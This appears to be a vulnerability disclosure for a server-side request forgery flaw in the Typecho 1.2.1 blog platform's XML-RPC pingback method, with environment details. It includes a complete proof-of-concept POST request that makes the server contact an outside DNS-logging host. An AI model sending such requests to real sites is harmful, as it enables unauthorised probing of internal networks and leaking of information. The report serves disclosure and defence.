# Typecho v1.2.1 SSRF vulnerability

| Field | Value |
| --- | --- |
| Product | Typecho |
| Version | v1.2.1 |
| CVE | — |
| Vulnerability type | SSRF |
| Status | closed |
| Original issue | [#11](https://github.com/Hebing123/cve/issues/11) |

---

### **Description**
Attackers can pass malicious URLs as parameters to the pingback.ping method by constructing malicious requests. The first parameter in this method allows passing any URL, and the server will send the request with that URL as a parameter. Due to the lack of effective input verification and filtering mechanisms, attackers can exploit this vulnerability to initiate server-side requests, which may lead to security issues such as sensitive information leakage and server resource abuse.
### **Proof of Concept**
![image](https://github.com/typecho/typecho/assets/66168888/4fdbf578-afb8-4fec-86bf-a9b0f3f6ecce)
```
POST /index.php/action/xmlrpc HTTP/1.1
Content-Length: 263
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip,deflate,br
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36
Host: 192.168.160.147
Connection: Keep-alive

<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param>
<value><string>http://npnjie.dnslog.cn/</string></value>
</param>
<param>
<value><string>http://192.168.160.147/index.php/archives/10/</string></value>
</param>
</params>
</methodCall>
```
![image](https://github.com/typecho/typecho/assets/66168888/79a11f85-d357-4619-9907-90c0fb75be6f)

###  问题出现的环境

- 操作系统版本：Ubuntu 20.04
- Apache/NGINX 版本：Nginx 1.22.1
- 数据库版本：5.7.34
- PHP 版本：7.4
- Typecho 版本：1.2.1
- 浏览器版本：Chrome/114.0.5735.289 Safari/537.36
